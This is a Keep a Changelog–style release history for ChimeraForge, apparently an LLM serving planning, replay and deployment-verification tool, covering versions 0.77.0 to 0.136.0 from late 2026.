# Changelog

All notable changes to ChimeraForge will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [0.136.0] - 2026-12-25

### Added

- `chimeraforge replay pair TRACE.json` and `chimeraforge.replay.replay_pair`
  run two digest-pinned finite-context neural language models with the
  weightspace extra. Compare every speculative token against target-only
  greedy output and inspect per-step acceptance, timings and slowdowns.
- [Serving replay](docs/serving-replay.md) covers the checkpoint format,
  tokenizer compatibility and how to train the included tiny reference pair.

## [0.135.0] - 2026-12-25

### Added

- `chimeraforge replay draft-budget TRACE.json` and
  `chimeraforge.replay.replay_draft_budget` compare a target-only baseline
  with measured per-depth costs using one matched acceptance cohort. Rank
  feasible depths with exact ratios and include draft residency and scratch.
- [Serving replay](docs/serving-replay.md) explains when declining acceptance,
  slow drafting or insufficient RAM favors a shallower depth or target alone.

## [0.134.0] - 2026-12-25

### Added

- `chimeraforge replay acceptance TRACE.json` and
  `chimeraforge.replay.replay_acceptance` count actual proposed and accepted
  prefixes. Use variable-depth steps or versioned vLLM counter snapshots.
- [Serving replay](docs/serving-replay.md) includes a pinned native counter
  capture, matching raw drafts and regeneration instructions. Counter resets
  and windows without identifiable denominators fail explicitly.

## [0.133.0] - 2026-12-25

### Added

- `chimeraforge replay tenants TRACE.json` and `chimeraforge.replay.replay_tenants`
  compare completion targets, deadline misses, pending deadlines and service
  time over a fixed window, including tenants that received no service.
- [Serving replay](docs/serving-replay.md) documents simultaneous admissions,
  exact virtual finish order and partial work at the window boundary.

## [0.132.0] - 2026-12-25

### Added

- `chimeraforge replay batching TRACE.json` and `chimeraforge.replay.replay_batching`
  compare prefill-first FCFS and decode-first chunked prefill. Inspect per-step
  budgets, queue order and end-to-end first-token and completion times.
- [Serving replay](docs/serving-replay.md) includes a mixed-length worked
  example. Missing iteration costs fail explicitly.

## [0.131.0] - 2026-12-25

### Added

- `chimeraforge replay queue TRACE.json` and `chimeraforge.replay.replay_queue`
  replay concurrent workers, bounded waiting space and cancellations.
  Inspect starts, completions, rejections, peak waiting and queue-inclusive
  latency without sleeping or calling a backend.
- [Serving replay](docs/serving-replay.md) explains simultaneous events and
  walks through a two-worker burst, cancellations and an idle gap.

## [0.130.0] - 2026-12-25

### Added

- `chimeraforge replay residency TRACE.json` and
  `chimeraforge.replay.replay_residency` select the tested pin set with the
  fewest cold bytes per memory budget. Inspect preloads, tenant misses,
  eviction order, model switches, staged bypasses and unknown transfer costs.
- `chimeraforge.replay.stored_adapter` uses a verified store inventory and
  admitted adapter to distinguish resident tensor bytes from cold reads.
  [Serving replay](docs/serving-replay.md) walks through the decision.

## [0.129.0] - 2026-12-25

### Added

- Replay a fixed page budget and best-fit adapter slots with
  `chimeraforge replay pools TRACE.json` or `chimeraforge.replay.replay_pools`.
  Locate denied admissions and failed growth, including incompatible slots
  with enough aggregate free bytes. Inspect internal waste after each event.
- `AdapterAdmission.replay_requirement()` binds the pool's rank and tensor
  bytes to the admitted base, adapter and configuration. See
  [serving replay](docs/serving-replay.md) for the trace and scope.

## [0.128.0] - 2026-12-25

### Added

- Compare tested cache sizes with `chimeraforge replay prefix-cache TRACE.json`
  or `chimeraforge.replay.replay_prefix_cache`. Each starts cold and replays
  the same ordered requests, counting exact reusable prefix pages, evictions
  and recomputed tokens. Optionally price that work in nanoseconds per token.
- [Serving replay](docs/serving-replay.md) includes a worked eviction trace
  and explains how to interpret token and page hit rates and capacity ties.

## [0.127.0] - 2026-12-25

### Replay live prefix memory

- Run `chimeraforge replay prefix-pages TRACE.json` or call `chimeraforge.replay.replay_prefix_pages` on a local trace.
- Inspect physical and private high-water bytes and a page timeline across appends and releases. Full prefixes share only inside the same namespace, model and adapter. Partial tails remain private.
- The [worked example](examples/replay/prefix-pages.json) reaches four live pages instead of seven private pages. See the [exact event semantics](docs/serving-replay.md).

## [0.126.0] - 2026-12-12

### Rank variants under measured deployment constraints

- Ranks verified recipient and materialized checkpoint candidates under explicit memory, startup and task-quality constraints.

## [0.125.0] - 2026-12-12

### Measure recipient startup and steady inference

- Profiles actual CPU recipient startup, repeated inference and peak worker memory with digest-bound samples and runtime identity.

## [0.124.0] - 2026-12-12

### Share verified components across variants

- Adds a transactional local weight store with verified object reuse, transfer accounting and offline restore.

## [0.123.0] - 2026-12-12

### Serve a staged CPU recipient

- Exports a verified linear recipient to Compose and serves raw-text predictions from one loaded CPU model.

## [0.122.0] - 2026-12-12

### Plan with verified local weights

- Checks materialized tensor bytes and admits a fixed local target against a memory budget.
- On Windows, staging waits briefly for readers of `current.json` to finish before replacing it atomically. A persistent lock leaves the prior generation selected.

## [0.121.0] - 2026-12-05

### Standalone recipient verification

- Stage a linear recipient, validate its ordered labels and logical weights, and run raw text through an isolated CPU worker.

## [0.120.0] - 2026-12-05

### Atomic offline runtime staging

- Copy only the verified runtime closure into an immutable local generation and select it with an atomic pointer replacement.

## [0.119.0] - 2026-12-05

### PEFT adapter admission

- Check ordinary LoRA adapters against the declared immutable base, actual SafeTensors headers and every targeted linear layer.

## [0.118.0] - 2026-12-05

### Weight-space footprint estimates

- Estimate cold and cached transfer bytes, local storage, decoded weights, auxiliary residency and staging from a verified manifest.

## [0.117.0] - 2026-12-05

### Offline weight-space verification

- Verify the declared sizes and SHA-256 of local weight-space files from the new Python library and CLI.
- Accept a separately pinned manifest and report physical verification independently of logical tensor declarations.

## [0.116.0] - 2026-11-27

### Minimum audit coverage

- Add an optional floor for cells contributing to the prediction scorecard while retaining the full audit on insufficient coverage.

## [0.115.0] - 2026-11-27

### Planning request preflight

- Validate CLI planning inputs and return a request status before live measurement, hardware probing, search, or artifact publication.

## [0.114.0] - 2026-11-26

### Saved deployment verification receipts

- Save value-redacted match or drift receipts atomically, with protection for the saved plan, declaration, and companion inputs.

## [0.113.0] - 2026-11-26

### Benchmark throughput regression gate

- Allow compare to enforce a throughput loss budget independently for every candidate while retaining its JSON output.

## [0.112.0] - 2026-11-26

### Complete catalog refresh policy

- Add an opt-in complete refresh policy for the CLI and SDK. Keep the existing catalog when any requested model cannot be resolved.

## [0.111.0] - 2026-11-25

### Planner request validation

- Use the typed SDK request validation for terminal, JSON, artifact, and MCP planning requests. Reject non-finite input before live measurement, model resolution, or search.
- Exercise refusal through installed CLI and MCP stdio, alongside valid plans and saved-plan replay.

## [0.110.0] - 2026-11-25

### Transactional catalog refresh

- Publish nonempty refreshes atomically. Keep the previous catalog on total resolution or publication failure so offline ranking can continue.
- Validate Ollama discovery responses before resolving or publishing the requested catalog.
- Report complete, partial, or failed refreshes as one JSON document. Failed refreshes return exit `1`.

## [0.108.0] - 2026-11-25

### Prediction audit evidence

- Require the full SHA-256 fingerprint when one is supplied. Include the full fingerprint in the Markdown audit.
- Protect the matrix, measurements, and planner corpus from all audit outputs. Validate both destinations and render all requested documents before separately atomic replacement.

## [0.107.0] - 2026-11-25

### Independent benchmark comparisons

- Compare every requested candidate independently. `--json` returns all matched rows as a flat array in candidate file order. `--grouped-json` returns per-candidate rows and both sides' unmatched configuration keys.
- Reject duplicate configurations within an input. Report unavailable metric values and deltas without counting them in aggregate changes.

## [0.106.2] - 2026-11-22

- Synchronize the native exporter cleanup test with a real published observation before starting the finite deadline. This stabilizes hosted Windows validation.
- Ship the exporter, systemd, benchmark, catalog, and output protection fixes listed under 0.106.1. The 0.106.1 GitHub tag was created, and its PyPI publication stopped at hosted validation.

## [0.106.1] - 2026-11-22

### Fixes from independent review

- Qualify only fleet observations committed by the monotonic deadline. A delayed caller wake-up cannot turn a later observation into an on-time pass.
- Preserve literal dollar signs in systemd executable paths. Refuse directory forms and executable quotes that systemd rejects.
- Compare every requested benchmark candidate and omit TTFT percentages when measurements are missing or contain unavailable samples.
- Keep the last usable catalog and exit nonzero when a source returns an invalid model list, refresh finds no resolved models, or the replacement cannot be published.
- Refuse audit outputs that alias input evidence or each other, and render the requested outputs before writing either.

### Saved benchmark report consistency

- Validate, count, and render the same loaded benchmark snapshot in the CLI. The SDK also binds a generated report to the files it consumed.
- Reject report destinations that alias benchmark inputs, including files collected through `--results-dir`, and replace standalone reports atomically.

## [0.106.0] - 2026-11-20

### Finite exporter final-observation requirement

- Add typed `FleetExporterRunPolicy` / `FleetExporterRunResult`, async `api.run_fleet_exporter` and optional CLI `--require-final-observation`. Capture the timeout boundary once, then qualify native freshness and every original bound slot after clean owned shutdown.
- Bind private population facts to the same immutable cache entry using held source/candidate intent; preserve raw clock uncertainty and native 3/4/5 priorities. A genuine late worker/listener failure overrides a captured PASS; joined flags alone do not prove success.
- Retain native cleanup failures across stop-discarded or later successful polls, including setup failures that raise after cleanup and the cancelled startup template. Completed-cleanup poll failures keep their existing unknown/recovery behavior.
- Preserve default public cache/readiness bytes and continuous/finite CLI records. Ungated SDK clean-close zero has `qualification_met=None`; selected CLI appends a safe count/state qualification receipt. No model, GPU, physical independence or deployment proof is claimed.
- Extend existing native/OS CLI/mTLS installed consumers and adverse clock/population/cancellation controls without new jobs, uploads or dependencies.

## [0.105.0] - 2026-11-20

### Optional study feasibility requirement

- Add typed `StudyFeasibilityPolicy` and `study --require-all-feasible` for native candidate existence in the base and every original scenario. Retain all rows and traces under the existing offline frozen context without extra replay or source resolution.
- Emit a separate complete ordinal requirement receipt and exit `1` when unmet; print/save it before exiting. Invalid input or output stays `2`. Omission, `None` and validated typed `False` preserve the old schema and completed-study exit `0`.
- Extend existing saved-plan/bundle SDK and installed CLI consumers for required success, late infeasibility and protected outputs. This is modeled feasibility, without deployment or measured performance proof.

## [0.104.0] - 2026-11-20

### Operator-declared systemd units

- Add `serving export|verify --format systemd --executable` and matching SDK controls for one declared vLLM/SGLang replica with explicit original TP x PP device selection. Preserve native argv/revision controls and loopback defaults without optimizer, executable probing, image pull or service start.
- Reuse a pure native unit renderer while retaining exact old plan-unit bytes. Verify bounded held declaration/unit bytes with categorical `/unit` drift and native 0/5/1 outcomes.
- Extend required Ubuntu systemd parser acceptance and existing installed declaration consumers; existing launch/Compose/Kubernetes exports retain their bytes.

## [0.103.0] - 2026-11-20

### Inventory check JSON/JUnit outputs

- Add optional `inventory-check --out/--junit` and typed `api.write_inventory_check` for one finalized whole original selector census. Preserve native 0/4/5 priority and adequate-free passes when only total memory is unknown; retain failures alongside incomplete evidence.
- Protect actual plan/CSV roles and mutual aliases before observation and publication. Private input/census metadata stays outside dataclass serialization and survives replacement. Requested outputs are admitted before separately atomic writes; XML has a complete 64 KiB cap.
- Extend the existing supplied-CSV installed consumer, required typing and lint scopes without adding jobs or hardware requirements.

## [0.102.0] - 2026-11-20

### Trace-envelope JUnit

- Add optional `trace-envelope --junit PATH` and typed `api.write_trace_envelope` for ordinary and whole-fleet saved assessments. Closed ordinal cases retain every original cell/execution, lower passing points and known breaches alongside incomplete evidence; complete native JSON and native exits remain unchanged.
- Admit both output buffers before separately atomic publication, with a 64 KiB complete XML limit and declared/consumed input alias guards. Extend the existing installed consumers and typing cohort.

## [0.101.0] - 2026-11-13

### Whole-fleet campaign load points

- Add `trace-envelope --fleet --plan --candidate-index` and typed `api.assess_fleet_trace_envelope` to assess declared finite load cells from strict saved whole-fleet campaigns. Every execution, original member and request is retained with ordinal diagnostics, native SLO conditions and exact input provenance.
- Include the fleet-envelope input and assessment modules in the existing hosted typecheck step.

## [0.100.0] - 2026-11-13

### Offline systemd deployment verification

- Add `deploy-verify --format systemd --executable` and typed `api.verify_systemd_deployment` for exact bounded native unit and required-companion comparisons against independently supplied plan/model/GPU intent. Reports expose categorical content drift and hashes.

## [0.99.0] - 2026-11-13

### Cached fleet exporter readiness

- Add GET/HEAD `/readyz` to the loopback exporter. A bounded JSON response reports cache readiness, freshness, age, sequence and native exit separately. Readiness uses the existing immutable snapshot without polling upstream.

### Deterministic evaluation tests

- Reuse the existing opt-in metric fixture for the placeholder-evaluation CLI regression, retaining both native metric calls and disclosure assertions while avoiding model downloads in unit tests.

## [0.98.0] - 2026-11-13

### JUnit reports for saved checks

- Add `--junit PATH` to `check` and `bundle check`. Write a bounded XML report from native comparison outcomes while keeping the usual stdout and exit codes. XML uses fixed labels and ordinal model rows.

## [0.97.0] - 2026-11-13

### Trace receipt destinations

- Reject unusable `--out` paths for ordinary, plan-bound, fleet and campaign traces before any backend call. Keep protected-input checks and atomic receipt publication. Whole-fleet campaigns can still create missing parent directories when writing the receipt.

## [0.96.0] - 2026-11-06

### Budget checks for dated serving quotes

- Add `serving quote --max-monthly-usd` and the typed `ServingQuoteBudgetPolicy`. Optional `--max-price-age-days` tightens the native snapshot age limit.
- Compare the exact listed decimal price for the whole-instance monthly estimate. The opt-in schema 2 reports within-budget, above-budget, stale or unknown separately from the native quote. Ordinary quotes retain schema 1.

## [0.95.0] - 2026-11-06

### Offline passive fleet reports

- Render a saved passive fleet monitor receipt against its original plan as static Markdown or HTML with `report --kind fleet-monitor` and `api.render_fleet_monitor_report`.
- Keep every original member and every recorded requested window. Show missing or unavailable evidence separately from observed zeros and retain native SLO and binding outcomes. Bounded reports omit private labels and protect both inputs from output aliases.

## [0.94.0] - 2026-11-06

### Kubernetes inspection for serving declarations

- Use `deploy-inspect --declaration` or `api.inspect_kubernetes_declaration` to compare all declared Deployments and Services against live Kubernetes objects. Both reuse the strict declaration exporter and existing read-only kubectl observation.
- Schema 2 binds the held declaration and independently rendered Kubernetes intent, keeps rollout separate and preserves complete JSON/JUnit evidence. Plan-based inspection retains schema 1.

## [0.93.0] - 2026-11-06

### Offline inventory arithmetic

- Read a bounded complete NVIDIA inventory CSV with `inventory-check --inventory-file` or `api.check_inventory(..., inventory_file=...)`. Both memory bases retain every original selector and native arithmetic without querying hardware.
- Use schema 3 for supplied evidence, with a separate typed observation and an accepted raw-byte hash. Invalid captures leave every original slot unknown. Live queries keep their existing schemas and defaults.

## [0.92.0] - 2026-11-06

This release is the first public package to include the merged 0.87–0.91 source features below.

### Build and release dependencies

- Update the pinned GitHub Actions for artifact upload and download, Python setup, and PyPI publishing.

### Continuous fixed-config fleet exporter

- Add typed async service ownership and actual `monitor-fleet-exporter` CLI, with a declared supported optional ASGI stack, prebound loopback listener and one sequential finite native poll worker.
- Serve immutable cached native gauges without backend contact on scrapes; retain every original member, native qualification, unknown numeric omission, monotonic expiry and immediate failure/reset/mismatch replacement of old PASS views.
- Hold saved-plan/request and opted-secure TLS/auth/mTLS settings; preserve anonymous native defaults and observed-window-only reset limits. Safe ordinal/configured-model labels omit private endpoint/model/operator labels.
- Extend original/rebuilt installed acceptance with real API/HTTP/OS CLI and CPU mTLS controls, invalid late-input refusal and joined shutdown. Controlled protocol evidence remains separate from engines, physical deployment and current hosted acceptance.

### Whole-campaign diagnostics

- Extend the existing static API/report CLI to complete native serial and original-fleet campaigns in HTML, SVG and Markdown. Retain all K executions, each original N/member/row, failed/incomplete/missing slots and known-zero versus unavailable observations.
- Reuse strict whole-campaign receiving and native child projections without pooled percentiles, rewritten gate math, favorable selection, optimizer execution or backend contact. Bind embedded-child representation labels and public source fingerprints honestly.
- Preserve native input/output profiles, protected aliases, private-data exclusion, escaped text and native measured panel geometry with unique IDs. Refuse a complete oversized document before publication without truncation.
- Extend the original/rebuilt installed consumer and hosted-only browser flow with complete saved campaign documents and two narrow synthetic campaign PNGs for visual review. Source, protocol, installed and browser evidence remain separate.

### Native chat trace replay

- Add frozen typed chat requests and closed private JSON role histories to existing ordinary, saved-plan, whole-fleet and serial campaign replay. Preserve independent rows, original routing/populations, explicit temperature and existing prompt defaults without flattening or synthetic usage.
- Use native chat SSE/NDJSON on vLLM, SGLang, TGI and Ollama with bounded streaming, role-only first-event handling, optional usage/null counts and a closed plain-text output policy. Ollama sends explicit no-truncate/no-shift controls; reported counts remain provider facts rather than authenticated model consumption.
- Bind mode, ordered role/content commitments and controls through strict native receipts, campaign/load declarations, gates, copy detection and static diagnostics. Admit expanded receipts to existing native byte profiles before publication, with early refusal when descriptors alone cannot fit. Retain secure TLS/authentication, source aliases, cooperative cancellation and owned-close boundaries.
- Extend original/rebuilt installed acceptance with actual chat CLI, native plan save/load, whole fleet, privacy, usage-known/unknown and diagnostic receiving; extend the existing hosted pinned CPU Ollama integration. Controlled protocol evidence is separate from engine/GPU/performance qualification.

### Operator-authored serving declarations

- Add typed `ServingRequest` and closed save/load declaration API plus actual `serving declare|quote|export|verify` CLI. Author concrete model/revision/backend/image, N/TP/PP/context/B and bounded native settings without inventing PlanRequest, PlanResult, model geometry or consumed-corpus evidence.
- Reuse dated native whole-instance billing with exact provider/instance/region, sources, age and explicit unknowns. N3/TP2/PP2 has 12 logical slots; an 8-GPU offer bills two whole instances, without assigning replicas to hosts or predicting capacity/SLO/token cost.
- Share native argv and config projections for per-replica launch entries, explicit one-host Compose layouts and all 2N Kubernetes objects. Bind declaration identity, keep old optimizer exports/defaults, and compare native configs through the existing bounded verifier.
- Admit typed/private data before copying/encoding and preserve schema/fingerprint validation. Revision/image fields remain operator claims, with fixed-reference flag spelling but unknown image/model/runtime compatibility. Keep all feasibility, quality, throughput, memory and deployment-readiness predictions null.
- Extend original/rebuilt installed acceptance with the real CLI save/load/quote/export/verify arc, all three formats, altered controls, source aliases, conflicting layouts and optimizer-misuse refusals.

### Selected-batch inventory memory preflight

- Add opt-in API/CLI `memory_basis="selected-batch"` / `--memory-basis selected-batch`, preserving default B1 report shape, labels and native inventory ownership. Keep all original ordered N x TP x PP slots; compare each device independently against the saved B1 rounding interval plus the saved active-sequence KV increment.
- Declare compatible calculator use at the actual native producing point and bind full saved model facts, B1, B, context, actual KV element size and degrees. Treat the declaration as structural compatibility, not authenticated code or producer identity; old, foreign, unsupported or inconsistent plans remain selected-batch unknown before contact.
- Support pure MHA/GQA, PP=1 and whole-head TP division no greater than KV heads. Retain exact fractions beyond the old inventory input's six-decimal domain, including the independent archived Qwen 784 MiB addition and context8193 boundary. Do not resolve today's model or reload/refit the coefficient corpus.
- Extend original/rebuilt installed consumers with genuine produce/save/load, API/CLI selected comparisons, complete fleets and exact legacy fixture bytes. Selected estimates cover resident active-context components only; idle/prefix pools, workspace, peaks, physical independence and deployment readiness remain unassessed.

## [0.86.0] - 2026-11-01

### Whole native trace diagnostics

- Add `api.render_trace_report` and existing `report --kind trace|fleet-trace --input` for strict ordinary/full original-fleet receipts. Retain every request/member, failed/unstarted/zero-assigned states and separate native execution/configuration/SLO/cleanup outcomes; reject plan/campaign envelopes without implicit unwrapping.
- Render complete static HTML/inline SVG, standalone SVG and Markdown from generated ordinals, fixed states, finite native timing/count facts and source hashes. Exclude identities, raw diagnostics and metadata; preserve global relative clocks, missing versus zero and native per-request TPOT basis without new quantiles or server-service claims.
- Count native compact input before eager copies, bound whole rendered UTF-8 output to 8 MiB and reuse exact LF bytes at guarded atomic saves/stdout. Keep private input protection outside public dataclass fields/copy/replace; preserve benchmark report defaults.
- Extend original/rebuilt installed consumers with actual API/CLI artifacts and raw byte parity. The existing Ubuntu job alone selects a nondefault pinned Playwright browser group for genuine saved-document rendering and two short-lived privacy-safe PNGs. Software/browser diagnostics do not qualify inference engines, GPUs or performance.

## [0.85.0] - 2026-11-01

### Read-only original Kubernetes inspection

- Add typed async `api.inspect_kubernetes_deployment` and `deploy-inspect` against held original plans and independent image/namespace/selection intent. Preserve all 2N resources and separate intent from native Deployment controller rollout, including missing, failed and unstarted observations.
- Reuse pinned native kubectl config projections and an owned enabled DenyAll kuberc; reject selected legacy auth providers before server contact. Bound owned processes, captured streams and observation work, retain cooperative cleanup/cancellation, and keep private config/path state outside persisted dataclass fields.
- Add complete protected JSON/JUnit publication with 3N+1 cases, whole-export refusal and fail-closed filesystem writes when private-reference inventory is unverified. Keep the exact offline verifier and existing deployment rendering unchanged.
- Extend installed controlled protocol/owned-process consumers and the existing kind job with a separate genuine-GPU-declaration live fixture, expected matching-intent/pending-rollout4, native adverse/auth/path controls and owned cleanup. No inference, scheduling, GPU readiness or capacity qualification is claimed.

## [0.84.0] - 2026-11-01

### Serial whole-original-fleet trace campaigns

- Execute K serial native whole-fleet traces from one held original plan/workload/routes/endpoints, preserving original N/TP/PP, every request/cap/route/global schedule and all failed/unstarted slots. Complete configuration mismatch stays separate from execution completeness and does not stop later runs.
- Add typed async campaign production, strict hold-once saved receiving, explicit K/native policy gates and complete protected JSON/JUnit through API and CLI. Reuse native per-execution eligibility and arithmetic; copied, missing, incomplete or mismatched evidence stays inconclusive before known regressions.
- Keep native child admission unchanged and record unavailable receipts with unknown completion. Bound new canonical exports to 16 MiB, logical pairs to 32 MiB and policy to 64 KiB without truncation; streamed finite canonical hashing preserves native parity. Private guard state stays outside persisted dataclass fields.
- Extend installed consumers with real owned CPU HTTPS API/CLI K2 controls for both native engine protocols, mTLS/adverse/alias cases and separate synthetic gate0/1/3. Extend the existing pinned three-member native CPU canary with actual API/CLI K2, retaining CPU-versus-modeled-GPU mismatch/gate3 rather than claiming GPU or performance qualification.

## [0.83.0] - 2026-11-01

### Whole-original-fleet passive SLO acceptance

- Add strict saved fleet-monitor receiving against the actual original plan and selection. Retain every native member/window/metadata prefix and native verdict; schema2 records effective requested controls, while recognizable bounded schema1 evidence keeps missing controls unavailable.
- Add `FleetMonitorGatePolicy`, `api.gate_fleet_monitors` and `gate --kind fleet-monitor` with explicit original plans, all-member/window/metric commitments and complete JSON/JUnit. Incomplete or ineligible evidence takes precedence over candidate native SLO breach; bucket bounds remain separate from confidence intervals or relative improvements.
- Bound exact public JSON traversal/materialization to 8 MiB before recursive copies or output. Reuse admitted bytes at file/stdout sinks and refuse oversize without truncation or premature paired publication. Typed reports retain native mismatch/breach priority; text/Prometheus-only operation remains available.
- Keep runtime input guards and held-wire snapshots outside public dataclass fields and `asdict`, while preserving copy/replace input protection and current-state validation.
- Extend source and installed original-wheel/rebuilt-sdist consumers with owned CPU HTTPS fixtures for both native engines, pass/breach/inconclusive gates, complete cases, input protection and actual raw stdout byte parity. These protocol fixtures do not qualify engines, GPUs, traffic authenticity or performance.

## [0.82.0] - 2026-10-31

### Authenticated active measurements

- Add runtime-only keyword-only `connection` settings to saved benchmarks and ordinary/saved-plan traces. Admit exact native vLLM/SGLang adapters and the configured HTTPS origin before discovery, construction or contact; preserve anonymous adapters, native metrics and serialized receipt schemas.
- Reuse verified private/default CA trust, optional named-environment bearer and client certificates across active preflight, before/after metadata and streaming generation. Add the same secure flags to `bench` and `trace`, including native sweeps and saved-candidate flows.
- Retain effective TLS inputs privately for output-alias checks. Guard known CLI intent before contact and actual generated benchmark filenames before writing; receipt saves recheck input aliases. The separate ordinary benchmark writer accepts an explicit runtime connection rather than inferring private input paths from serialized results.
- Categorize standard HTTPX/httpcore message, argument, exception and stack fields before the caller's record factory during secure native owner lifetimes. Preserve nested/concurrent anonymous behavior, caller factory chaining and ownership-aware restoration. Secure backend closure retains its owned close task through repeated caller cancellation. Secure ordinary/saved traces reuse native owned-generation/task joins after a controlled actual-CPython 3.10 executor probe demonstrated legacy repeated-cancellation detachment; anonymous scheduling remains unchanged.
- Exercise source and installed CLI/API with owned CPU HTTPS/auth/mTLS protocol fixtures, adverse trust/origin/stream cases and input preservation. These fixtures do not qualify actual inference engines, models, GPUs, capacity or performance.

### Supported dependency baseline

- Require Python 3.11 or later and unmarked `filelock>=4.2.1,<5` for eval/dev. The former Python 3.10 branch selected filelock 3.20.3; current advisories cover that version, and the patched release requires Python 3.11. Withdraw the unsupported unaffected-API claim and align the advertised interpreter, typing/lint targets and hosted matrix.
- Audit every versioned registry pair in the universal lock together with installed external packages. Separate conflicting versions into the minimum number of exact-pin batches and run the native strict pip-audit CLI for each, without marker-based omission or advisory suppression.

### Coverage qualification budget

- Give the existing complete branch-coverage job 30 minutes and report its 20 slowest test durations. The [0.82 release coverage job](https://github.com/Sahil170595/Chimeraforge/actions/runs/41268004293/job/124734757861) reported 5,334 passing tests and 2 skips but exceeded its 20-minute budget before ratchet qualification. Preserve all tests, branch/report options and coverage floors; the cancelled run is not a full CI pass.

## [0.81.0] - 2026-10-29

### Kubernetes declarations and independent intent

- Add deterministic bounded JSON Kubernetes export with typed namespace/prefix/node selectors: all original N online Linux CUDA vLLM/SGLang members, each with one Deployment and ClusterIP Service, native TP/PP/quant/checkpoint/cache/batch fidelity and explicit GPU resource requests. Encode literal dollars once for native Kubernetes argv expansion; preserve legacy export defaults and bytes.
- Add explicit Kubernetes intent to `api.verify_deployment` and `deploy-verify`, retaining match 0, redacted drift 5 and invalid 1. Protect source/config identities and bounded JSON admission; expected intent is never recovered from the manifest.
- Extend original-wheel/rebuilt-sdist CLI/API consumers and add a required pinned hosted kind strict server-dry-run job with invalid-resource controls, independently detected admitted drift and owned cluster/process/network cleanup. This qualifies API admission only, with no feature workload persistence or image, scheduling, inference, GPU, readiness or capacity claim.

## [0.80.0] - 2026-10-29

### Original-fleet regression decisions

- Add closed `FleetTraceGatePolicy`, sync `api.gate_fleet_traces` and `gate --kind fleet-trace`: one whole original fleet per arm, with exact source/selection, ordered work/routes and common client controls. Require every original member to contribute eligible before/after identity, binding and cache evidence.
- Reuse native full-row/common-horizon regression math, strict threshold comparisons and observed-condition/cache semantics. Retain adverse and inactive members; any evidence blocker returns 3 before known regression 1, preserving available arithmetic. Label-invariant semantic-copy checks include original N and the member multiset without claiming independent executions or authenticated inputs.
- Keep the public original-fleet receiver strict while admitting both held receipts under one combined 32 MiB budget, plus a separate bounded policy. Retain outer raw-byte identity separately from native projections and protect typed inherited inputs.
- Write bounded decision JSON and escaped JUnit from one finalized result, checking both payloads and destinations before per-file atomic replacements. JUnit separates population/metric cases, errors for inconclusive evidence and failures for eligible regressions; two outputs are not a transaction.
- Exercise actual API/CLI/JUnit pass/regression/inconclusive controls in existing installed wheel/rebuilt-sdist consumers. Consume the existing unchanged native CPU fleet API/CLI reports as adverse gate evidence without additional inference or forced GPU/capacity qualification.

## [0.79.0] - 2026-10-29

### Original-fleet scheduled trace

- Add typed async `api.replay_fleet_trace`, frozen `TraceRoute`/`FleetTraceReplay`, `trace-fleet` and strict `api.load_fleet_trace`. Hold the original plan, workload and closed one-to-one routes before contact; require exactly the original N direct endpoints without changing model, TP/PP, batch, output caps or saved targets.
- Use one native row population, schedule, generation semaphore and deadline across members. Whole preflight/before-metadata admission precedes generation; retain failed, partial, unstarted and zero-assigned members. Member metadata compares one declared member without rewriting original N or conflating data parallelism.
- Own generation/phase tasks, join-only aggregates and clients through a shared final cooperative cleanup allowance and repeated caller cancellation. Timed-out generation keeps its global semaphore lease until its owned child stops; every client close is attempted even after allowance exhaustion.
- Recompute strict receiving schema, native row projections, route/slot references, common-horizon goodput and saved bindings. Empty members cannot vacuously pass token/latency/SLO checks. Execution completion, known mismatch, native SLO and cleanup are separate; fingerprints are integrity checks, not origin or physical authentication.
- Inherit per-ID verified HTTPS for vLLM/SGLang; refuse opted-secure Ollama before contact. CLI output admission protects every saved/workload/routes/TLS input by path and file identity. Controlled CPU protocol acceptance and the bounded pinned three-daemon native CPU canary do not qualify GPU execution, physical independence, prediction accuracy or capacity.

### Qualification

- Make TLS 1.2 the explicit protocol floor in the separate owned fleet-trace mTLS fixture, matching the monitoring fixture policy. Supported Python versions already default to this minimum; application TLS, trust and cleanup behavior are unchanged.

## [0.78.0] - 2026-10-29

### Runtime HTTPS and authenticated monitoring

- Runtime-only `MonitorConnection` and named-environment CLI options supply verified HTTPS, private CA replacement, bearer authentication and optional client certificates to standalone, saved-plan and complete declared-fleet monitoring. The same origin-bound policy covers metrics and all before/after vLLM/SGLang metadata, including both actual fleet transport pools; redirects are refused.
- Prepare all secure fleet settings before contact. Explicit mappings (including empty mappings) require HTTPS for every original endpoint; credentials are assigned per ID without implicit broadcast. Secrets, environment names and certificate paths stay outside saved requests and reports; secure failures use categorical diagnostics. Explicit trust bypasses HTTPX proxy/CA discovery and implicit SSL key logging without mutating process environment.
- Both CLI boundaries protect every explicit TLS file and saved-plan input against Prometheus output path/file-identity aliases before connection preparation or network contact.
- Keep native evidence, budgets, failure priorities, anonymous defaults and owned cleanup. Real owned CPU TLS/auth/mTLS fixtures exercise source and installed CLI/API; they do not qualify physical servers, GPUs, running weights or capacity. Declare the already locked `certifi` as a direct core dependency without changing external package versions.

### Qualification

- Make the trace generation-timeout fixture give readiness a separate bounded allowance while retaining the real 20 ms native generation timeout. Controlled delayed-metadata and removed-generation-timeout negative cases preserve partial rows, semaphore queue ordering and owned cleanup. This corrects a demonstrated fixture timing assumption; production trace behavior is unchanged.
- Make TLS 1.2 the explicit protocol floor in the owned CPU TLS fixture after a CodeQL finding about its implicit floor. Supported Python versions already default to this minimum; application TLS, trust, mTLS and cleanup behavior are unchanged.

## [0.77.0] - 2026-10-28

### Queried inventory and saved memory arithmetic

- `inventory-check` and typed async `api.check_inventory` retain every original ordered replica/TP/PP selector, resolve one strict bounded NVIDIA inventory observation, and compare each reported free-memory value with the saved per-GPU modeled batch-one baseline. The exact rounding interval is independent of caller Decimal settings; it bounds serialization rounding, not model error or runtime demand.
- Complete known selector absence or baseline shortfall returns 5; unavailable, malformed, duplicate or incomplete observations return 4. Invalid source/options/selection return 1 before contact. Unsupported valid saved fidelity/basis retains all slots with unknown evidence without probing or reconstructing a model.
- Owned native launch, bounded stdout/stderr readers and cleanup survive cancellation, including pending launch and repeated cancellation. MIG Enabled, Disabled and N/A remain raw diagnostics with identical arithmetic treatment. Every receipt keeps `deployment_ready: null`; no physical independence, summed capacity, allocation or runtime-peak claim is made.
- Installed wheel and rebuilt-sdist consumers exercise complete CLI/API protocol controls and hosted CPU unavailability while preserving original plan bytes. Synthetic process fixtures qualify the contract only, not GPU execution.
